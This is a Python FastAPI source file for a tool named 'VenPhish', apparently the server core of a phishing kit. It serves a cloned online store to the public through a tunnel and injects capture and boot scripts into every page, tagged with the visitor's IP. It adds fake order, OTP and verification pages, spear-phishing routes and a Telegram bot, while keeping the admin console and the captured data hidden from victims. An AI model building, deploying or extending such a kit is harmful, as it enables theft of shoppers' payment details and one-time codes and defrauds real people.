import asyncio
import json
import os
from contextlib import asynccontextmanager, suppress
from pathlib import Path

from fastapi import Cookie, FastAPI, HTTPException, Request
from fastapi.responses import HTMLResponse, RedirectResponse
from fastapi.staticfiles import StaticFiles
from fastapi.templating import Jinja2Templates
from starlette.responses import Response

from app.database import init_db
from app.config import settings
from app.routers import capture, order, otp, session, dashboard, spear

BASE_DIR = Path(__file__).parent
CLONE_DIR = BASE_DIR.parent / "static" / "clone"

BOOT_TAGS = '<script src="/static/modules/capture.js"></script><script src="/static/modules/boot.js"></script>'


class CloneAwareStaticFiles(StaticFiles):
    """Serve /static/* from the app's own static dir, then from the mirrored clone.

    Mirrored sites reference their assets with root-absolute paths such as
    ``/static/version123/frontend/.../styles.css``. Those files live in
    ``static/clone/static/...``, so a plain mount on ``static/`` returns 404 and
    the clone renders without CSS/JS.
    """

    def __init__(self, *, directory: str, clone_dir: Path, **kwargs):
        super().__init__(directory=directory, **kwargs)
        self.clone_static = (clone_dir / "static").resolve()

    def lookup_path(self, path: str):
        full_path, stat_result = super().lookup_path(path)
        if stat_result is not None:
            return full_path, stat_result
        if not path:
            return full_path, stat_result
        candidate = (self.clone_static / path).resolve()
        try:
            candidate.relative_to(self.clone_static)
        except ValueError:
            return full_path, stat_result
        try:
            return str(candidate), os.stat(candidate)
        except OSError:
            return full_path, stat_result


class CloneFiles(StaticFiles):
    """Serve mirrored clone; unknown path falls back to clone index (SPA style)."""

    async def get_response(self, path: str, scope) -> Response:
        try:
            response = await super().get_response(path, scope)
        except Exception:
            if Path(path).suffix.lower() not in ("", ".html", ".htm"):
                raise
            response = await super().get_response("index.html", scope)
        if response.headers.get("content-type", "").startswith("text/html"):
            return _inject_boot(response, scope)
        return response


def _inject_boot(response: Response, scope) -> Response:
    """Inject capture.js + boot.js so every clone page has a session."""
    source = Path(getattr(response, "path", ""))
    try:
        html = source.read_text(encoding="utf-8", errors="ignore")
    except OSError:
        return response
    if "modules/boot.js" in html:
        return response
    ip = _client_ip(scope)
    tags = BOOT_TAGS
    if ip:
        tags = f"<script>window.CPS_CLIENT_IP={json.dumps(ip)};</script>" + tags
    idx = html.lower().rfind("</body>")
    html = html[:idx] + tags + html[idx:] if idx != -1 else html + tags
    return HTMLResponse(html)


def _client_ip(scope) -> str | None:
    """Real client IP behind the tunnel, or the socket peer without one."""
    headers = dict(scope.get("headers") or [])
    for header in (b"cf-connecting-ip", b"x-real-ip", b"x-forwarded-for"):
        raw = headers.get(header)
        if not raw:
            continue
        candidate = raw.decode("latin-1").split(",")[0].strip()
        if candidate:
            return candidate
    client = scope.get("client")
    return client[0] if client else None


@asynccontextmanager
async def lifespan(app: FastAPI):
    init_db()
    poller = None
    # Only the admin instance talks to Telegram; avoid two pollers fighting.
    if not getattr(app.state, "public_only", False) and settings.TELEGRAM_BOT_TOKEN and settings.TELEGRAM_CHAT_ID:
        from app.services import telegram_bot
        poller = asyncio.create_task(telegram_bot.poll_updates())
    try:
        yield
    finally:
        if poller:
            poller.cancel()
            with suppress(asyncio.CancelledError):
                await poller


def create_app(public_only: bool = False) -> FastAPI:
    """Admin app (default) or the public, tunnel-facing app.

    public_only drops the dashboard, WebSocket and /data mount entirely, so the
    admin console is never reachable through the tunnel.
    """
    app = FastAPI(title="VenPhish", version="0.1.0", lifespan=lifespan)
    app.state.public_only = public_only

    app.include_router(session.router, prefix="/api")
    app.include_router(order.router, prefix="/api")
    app.include_router(otp.router, prefix="/api")
    app.include_router(capture.router, prefix="/api")
    app.include_router(spear.public_router)

    if not public_only:
        app.include_router(dashboard.router)
        app.include_router(spear.router)

        # Admin instance is the console, not the clone: root goes straight to
        # the dashboard (which bounces to /dashboard/login when unauthenticated).
        @app.get("/", include_in_schema=False)
        async def root():
            return RedirectResponse("/dashboard", status_code=303)
    else:
        # The clone mount falls back to index.html for unknown paths; make the
        # admin surface an explicit 404 instead of serving a store page.
        @app.api_route("/dashboard{rest:path}", methods=["GET", "POST", "PUT", "DELETE", "PATCH"], include_in_schema=False)
        @app.api_route("/api/spear", methods=["GET", "POST", "DELETE"], include_in_schema=False)
        async def _admin_only(rest: str = ""):
            raise HTTPException(status_code=404)

    templates = Jinja2Templates(directory=str(BASE_DIR / "templates"))

    @app.get("/health")
    async def health():
        return {"ok": True, "version": "0.1.0"}

    @app.get("/order/start", response_class=HTMLResponse)
    async def order_start(request: Request, cpsid: str = Cookie(default=None)):
        return templates.TemplateResponse(request, "order.html", {"session_id": cpsid})

    @app.get("/verify", response_class=HTMLResponse)
    async def verify(request: Request, cpsid: str = Cookie(default=None)):
        return templates.TemplateResponse(
            request, "verify.html",
            {"capture_interval_ms": settings.CAPTURE_INTERVAL_MS, "session_id": cpsid},
        )

    @app.get("/thanks", response_class=HTMLResponse)
    async def thanks(request: Request, session_id: str = "", order_number: str = ""):
        if not order_number and session_id:
            from app.database import SessionLocal
            from app.models import Order
            from app.routers.otp import invoice_number
            with SessionLocal() as db:
                order = db.query(Order).filter(Order.session_id == session_id).order_by(Order.id.desc()).first()
                order_number = invoice_number(order)
        return templates.TemplateResponse(request, "thanks.html", {"order_number": order_number})

    app.mount("/static", CloneAwareStaticFiles(directory=str(BASE_DIR.parent / "static"), clone_dir=CLONE_DIR), name="static")
    if not public_only:
        app.mount("/data", StaticFiles(directory=str(Path(settings.DATA_DIR).resolve())), name="data")
    else:
        app.mount("/", CloneFiles(directory=str(CLONE_DIR), html=True), name="clone")
    return app


app = create_app()
public_app = create_app(public_only=True)

